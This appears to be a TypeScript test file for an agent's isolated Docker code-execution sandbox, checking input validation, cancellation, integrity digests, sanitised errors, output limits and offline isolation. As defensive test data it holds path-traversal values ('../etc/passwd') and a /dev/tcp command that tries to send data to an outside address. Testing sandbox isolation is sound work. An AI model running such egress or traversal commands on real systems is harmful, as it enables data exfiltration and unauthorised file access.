import { describe, expect, test } from "bun:test";
import type { Execution } from "../../packages/identity";
import { digest } from "../../packages/sandbox";
import type { createWorkspace } from "../../packages/workspace";
import { type Computer, compute } from "./computer";

type Workspace = Pick<ReturnType<typeof createWorkspace>, "export">;

const image = process.env.MIRLA_TEST_IMAGE;
const socket = process.env.MIRLA_DOCKER_SOCKET;

const execution: Execution = {
	personId: "person-1",
	agentId: "agent-1",
	agentRevision: "rev-1",
	workspaceId: "workspace-1",
	goalId: "goal-1",
	grantRevision: "grant-1",
	sourceId: null,
	executionId: "exec-1",
};

const baseConfig: Computer = {
	socket: socket ?? `/missing-${crypto.randomUUID()}`,
	image: image ?? `sha256:${"0".repeat(64)}`,
	seconds: 6,
	bytes: 64 * 1024,
};

function stubWorkspace(
	files: Record<string, { path: string; content: Buffer; digest?: string }>,
	calls?: { execution: Execution; revisionId: string }[],
): Workspace {
	return {
		async export(bound, revisionId) {
			calls?.push({ execution: { ...bound }, revisionId });
			const entry = files[revisionId];
			if (!entry) throw Error(`Missing private file at /secret/${revisionId}`);
			return {
				revisionId,
				path: entry.path,
				digest: entry.digest ?? digest(entry.content),
				size: entry.content.byteLength,
				content: Buffer.from(entry.content),
			};
		},
	};
}

test("reject invalid JSON input before check, workspace or engine access", async () => {
	const sha = digest("hello");
	const rev = "rev-0";
	const invalidInputs = [
		"",
		"{bad",
		"null",
		"[]",
		"123",
		'"echo hi"',
		"{}",
		JSON.stringify({ code: "echo hi" }),
		JSON.stringify({ inputs: [] }),
		JSON.stringify({ code: "echo hi", inputs: [], packages: [] }),
		JSON.stringify({ code: "echo hi", inputs: [], exports: 1 }),
		JSON.stringify({ code: "echo hi", inputs: [], extra: true }),
		'{"code":"echo hi","inputs":[],"__proto__":{}}',
		JSON.stringify({ code: "", inputs: [] }),
		JSON.stringify({ code: "   \n\t ", inputs: [] }),
		JSON.stringify({ code: 42, inputs: [] }),
		JSON.stringify({ code: "echo \u0000", inputs: [] }),
		String.raw`{"code":"echo \uD800","inputs":[]}`,
		JSON.stringify({ code: "a".repeat(128 * 1024 + 1), inputs: [] }),
		JSON.stringify({ code: "echo hi", inputs: null }),
		JSON.stringify({ code: "echo hi", inputs: {} }),
		JSON.stringify({
			code: "echo hi",
			inputs: Array.from({ length: 33 }, (_, i) => ({
				revisionId: `rev-${i}`,
				sha256: sha,
			})),
		}),
		JSON.stringify({ code: "echo hi", inputs: [null] }),
		JSON.stringify({ code: "echo hi", inputs: [{ revisionId: rev }] }),
		JSON.stringify({ code: "echo hi", inputs: [{ sha256: sha }] }),
		JSON.stringify({
			code: "echo hi",
			inputs: [{ revisionId: rev, sha256: sha, path: "/etc/passwd" }],
		}),
		JSON.stringify({
			code: "echo hi",
			inputs: [{ revisionId: "../etc/passwd", sha256: sha }],
		}),
		JSON.stringify({
			code: "echo hi",
			inputs: [{ revisionId: "/input/0", sha256: sha }],
		}),
		JSON.stringify({
			code: "echo hi",
			inputs: [{ revisionId: "a".repeat(129), sha256: sha }],
		}),
		JSON.stringify({
			code: "echo hi",
			inputs: [{ revisionId: rev, sha256: sha.toUpperCase() }],
		}),
		JSON.stringify({
			code: "echo hi",
			inputs: [{ revisionId: rev, sha256: `sha256:${sha}` }],
		}),
		JSON.stringify({
			code: "echo hi",
			inputs: [
				{ revisionId: rev, sha256: sha },
				{ revisionId: rev, sha256: digest("other") },
			],
		}),
		`{"code":"${"a".repeat(1024 * 1024)}","inputs":[]}`,
	];

	let checks = 0;
	const reads: { execution: Execution; revisionId: string }[] = [];
	const workspace = stubWorkspace(
		{ [rev]: { path: "private/a.txt", content: Buffer.from("hello") } },
		reads,
	);
	const check = async () => {
		checks++;
	};

	for (const bad of invalidInputs) {
		await expect(
			compute(baseConfig, workspace, execution, bad, check),
		).rejects.toThrow("Invalid computer input");
	}
	expect(checks).toBe(0);
	expect(reads).toHaveLength(0);
});

test("reject invalid configuration or unbound execution before check or engine access", async () => {
	let checks = 0;
	const reads: { execution: Execution; revisionId: string }[] = [];
	const workspace = stubWorkspace({}, reads);
	const check = async () => {
		checks++;
	};
	const validInput = JSON.stringify({
		code: "printf ok >/stage/0",
		inputs: [],
	});

	for (const badConfig of [
		{ ...baseConfig, socket: "relative.sock" },
		{ ...baseConfig, socket: "/tmp/\0bad.sock" },
		{ ...baseConfig, image: "alpine:latest" },
		{ ...baseConfig, seconds: 0 },
		{ ...baseConfig, seconds: 61 },
		{ ...baseConfig, seconds: 1.5 },
		{ ...baseConfig, bytes: 0 },
		{ ...baseConfig, bytes: 4 * 1024 * 1024 + 1 },
	]) {
		await expect(
			compute(badConfig, workspace, execution, validInput, check),
		).rejects.toThrow("Invalid computer configuration");
	}

	await expect(
		compute(
			baseConfig,
			workspace,
			{ ...execution, agentId: undefined },
			validInput,
			check,
		),
	).rejects.toThrow("Missing sandbox assignment");
	await expect(
		compute(
			baseConfig,
			workspace,
			{ ...execution, agentRevision: "" },
			validInput,
			check,
		),
	).rejects.toThrow("Missing sandbox assignment");

	expect(checks).toBe(0);
	expect(reads).toHaveLength(0);
});

test("propagate cancellation before initial authorization, before read and before launch", async () => {
	const content = Buffer.from("synthetic-data");
	const rev = "11111111-1111-4111-8111-111111111111";
	const input = JSON.stringify({
		code: "cat /input/0 >/stage/0",
		inputs: [{ revisionId: rev, sha256: digest(content) }],
	});
	const missingConfig: Computer = {
		...baseConfig,
		socket: `/missing-${crypto.randomUUID()}`,
	};

	const err1 = new Error("Cancelled at initial authorization");
	const reads1: { execution: Execution; revisionId: string }[] = [];
	try {
		await compute(
			missingConfig,
			stubWorkspace({ [rev]: { path: "secret/a.txt", content } }, reads1),
			execution,
			input,
			async () => {
				throw err1;
			},
		);
		throw Error("Expected rejection");
	} catch (error) {
		expect(error).toBe(err1);
	}
	expect(reads1).toHaveLength(0);

	const err2 = new Error("Cancelled before workspace read");
	const reads2: { execution: Execution; revisionId: string }[] = [];
	let calls2 = 0;
	try {
		await compute(
			missingConfig,
			stubWorkspace({ [rev]: { path: "secret/a.txt", content } }, reads2),
			execution,
			input,
			async () => {
				if (++calls2 === 2) throw err2;
			},
		);
		throw Error("Expected rejection");
	} catch (error) {
		expect(error).toBe(err2);
	}
	expect(reads2).toHaveLength(0);

	const err3 = new Error("Cancelled before Docker launch");
	const reads3: { execution: Execution; revisionId: string }[] = [];
	let calls3 = 0;
	try {
		await compute(
			missingConfig,
			stubWorkspace({ [rev]: { path: "secret/a.txt", content } }, reads3),
			execution,
			input,
			async () => {
				if (++calls3 === 3) throw err3;
			},
		);
		throw Error("Expected rejection");
	} catch (error) {
		expect(error).toBe(err3);
	}
	expect(reads3).toHaveLength(1);
	expect(reads3[0]).toEqual({ execution, revisionId: rev });
});

test("a revision withdrawn after preparation blocks launch", async () => {
	const revisionId = "11111111-1111-4111-8111-111111111111";
	const content = Buffer.from("private");
	const source = stubWorkspace({ [revisionId]: { path: "file.txt", content } });
	let reads = 0;
	await expect(
		compute(
			{ ...baseConfig, socket: `/missing-${crypto.randomUUID()}` },
			{
				async export(e, id) {
					if (++reads > 1) throw Error("private detail");
					return source.export(e, id);
				},
			},
			execution,
			JSON.stringify({
				code: "cat /input/0 >/stage/0",
				inputs: [{ revisionId, sha256: digest(content) }],
			}),
			async () => {},
		),
	).rejects.toThrow("Input access unavailable");
	expect(reads).toBe(2);
});

test("enforce supplied digest, sanitize workspace errors and never fall back to host", async () => {
	const content = Buffer.from("expected-bytes");
	const rev = "22222222-2222-4222-8222-222222222222";
	const missingConfig: Computer = {
		...baseConfig,
		socket: `/missing-${crypto.randomUUID()}`,
	};
	const input = JSON.stringify({
		code: "cat /input/0 >/stage/0",
		inputs: [{ revisionId: rev, sha256: digest(content) }],
	});

	await expect(
		compute(
			missingConfig,
			stubWorkspace({
				[rev]: {
					path: "private/secret-path.txt",
					content: Buffer.from("tampered-bytes"),
				},
			}),
			execution,
			input,
			async () => {},
		),
	).rejects.toThrow("Integrity mismatch");

	try {
		await compute(
			missingConfig,
			stubWorkspace({}),
			execution,
			input,
			async () => {},
		);
		throw Error("Expected rejection");
	} catch (error) {
		expect(error).toBeInstanceOf(Error);
		const message = (error as Error).message;
		expect(message).toBe("Input access unavailable");
		expect(message).not.toContain("/secret/");
	}

	await expect(
		compute(
			missingConfig,
			stubWorkspace({}),
			execution,
			JSON.stringify({ code: "printf host >/stage/0", inputs: [] }),
			async () => {},
		),
	).rejects.toThrow("unavailable");
});

describe.skipIf(!image || !socket)("real isolated Docker computer", () => {
	test("run synthetic isolated calculation with bound workspace export and ephemeral JSON output", async () => {
		const secretPath = "private/clients/canary-path.csv";
		const source = Buffer.from(
			["alpha,10", "beta,25", "café,7", ""].join("\n"),
		);
		const rev = "33333333-3333-4333-8333-333333333333";
		const reads: { execution: Execution; revisionId: string }[] = [];
		let checks = 0;

		const workspace = stubWorkspace(
			{ [rev]: { path: secretPath, content: source } },
			reads,
		);
		const input = JSON.stringify({
			code: `test ! -e previous
touch previous
test "$(id -u)" = 65534
test ! -e /sys/class/net/eth0
echo "private-stderr-noise" >&2
echo "private-stdout-noise"
total=$(awk -F, '{s+=$2} END {print s}' /input/0)
printf 'café:%s' "$total" >/stage/0`,
			inputs: [{ revisionId: rev, sha256: digest(source) }],
		});

		const result = await compute(
			baseConfig,
			workspace,
			execution,
			input,
			async () => {
				checks++;
			},
		);
		expect(result).toEqual({
			text: "café:42",
			sha256: digest("café:42"),
		});
		expect(Object.keys(result as Record<string, unknown>).sort()).toEqual([
			"sha256",
			"text",
		]);
		const serialized = JSON.stringify(result);
		expect(serialized).not.toContain(secretPath);
		expect(serialized).not.toContain("private-stderr-noise");
		expect(serialized).not.toContain("private-stdout-noise");
		expect(serialized).not.toContain("manifest");
		expect(serialized).not.toContain(socket ?? "");
		expect(reads).toEqual(Array(3).fill({ execution, revisionId: rev }));
		expect(checks).toBe(9);

		const second = await compute(
			baseConfig,
			workspace,
			execution,
			JSON.stringify({
				code: "test ! -e previous; printf clean >/stage/0",
				inputs: [],
			}),
			async () => {},
		);
		expect(second).toEqual({ text: "clean", sha256: digest("clean") });
	}, 30000);

	test("cancel before output release blocks result", async () => {
		for (const failAt of [3, 4]) {
			const releaseAbort = new Error(`Cancelled before release (${failAt})`);
			let checks = 0;
			try {
				await compute(
					baseConfig,
					stubWorkspace({}),
					execution,
					JSON.stringify({
						code: "printf withheld >/stage/0",
						inputs: [],
					}),
					async () => {
						if (++checks === failAt) throw releaseAbort;
					},
				);
				throw Error("Expected rejection");
			} catch (error) {
				expect(error).toBe(releaseAbort);
			}
			expect(checks).toBe(failAt);
		}
	}, 30000);

	test("enforce 16 KiB cap, smaller config.bytes, strict UTF-8, offline isolation and sanitized failures", async () => {
		const workspace = stubWorkspace({});

		await expect(
			compute(
				{ ...baseConfig, bytes: 4 },
				workspace,
				execution,
				JSON.stringify({
					code: "printf '12345' >/stage/0",
					inputs: [],
				}),
				async () => {},
			),
		).rejects.toThrow("Export limit exceeded");

		const exact = await compute(
			{ ...baseConfig, bytes: 1024 * 1024 },
			workspace,
			execution,
			JSON.stringify({
				code: String.raw`head -c 16384 /dev/zero | tr '\0' 'a' >/stage/0`,
				inputs: [],
			}),
			async () => {},
		);
		expect(exact).toEqual({
			text: "a".repeat(16384),
			sha256: digest("a".repeat(16384)),
		});

		await expect(
			compute(
				{ ...baseConfig, bytes: 1024 * 1024 },
				workspace,
				execution,
				JSON.stringify({
					code: String.raw`head -c 16385 /dev/zero | tr '\0' 'a' >/stage/0`,
					inputs: [],
				}),
				async () => {},
			),
		).rejects.toThrow("Export limit exceeded");

		await expect(
			compute(
				baseConfig,
				workspace,
				execution,
				JSON.stringify({
					code: String.raw`printf '\377\376' >/stage/0`,
					inputs: [],
				}),
				async () => {},
			),
		).rejects.toThrow("Computer output must be valid UTF-8");

		await expect(
			compute(
				baseConfig,
				workspace,
				execution,
				JSON.stringify({
					code: String.raw`printf 'a\0b' >/stage/0`,
					inputs: [],
				}),
				async () => {},
			),
		).rejects.toThrow("Computer output must be valid UTF-8");

		try {
			await compute(
				baseConfig,
				workspace,
				execution,
				JSON.stringify({
					code: "echo leaked-secret-stderr >&2; echo bad >/dev/tcp/192.0.2.1/80",
					inputs: [],
				}),
				async () => {},
			);
			throw Error("Expected rejection");
		} catch (error) {
			expect(error).toBeInstanceOf(Error);
			const message = (error as Error).message;
			expect(message).toBe("Pipeline failed");
			expect(message).not.toContain("leaked-secret-stderr");
			expect(message).not.toContain(socket ?? "");
		}
	}, 30000);
});
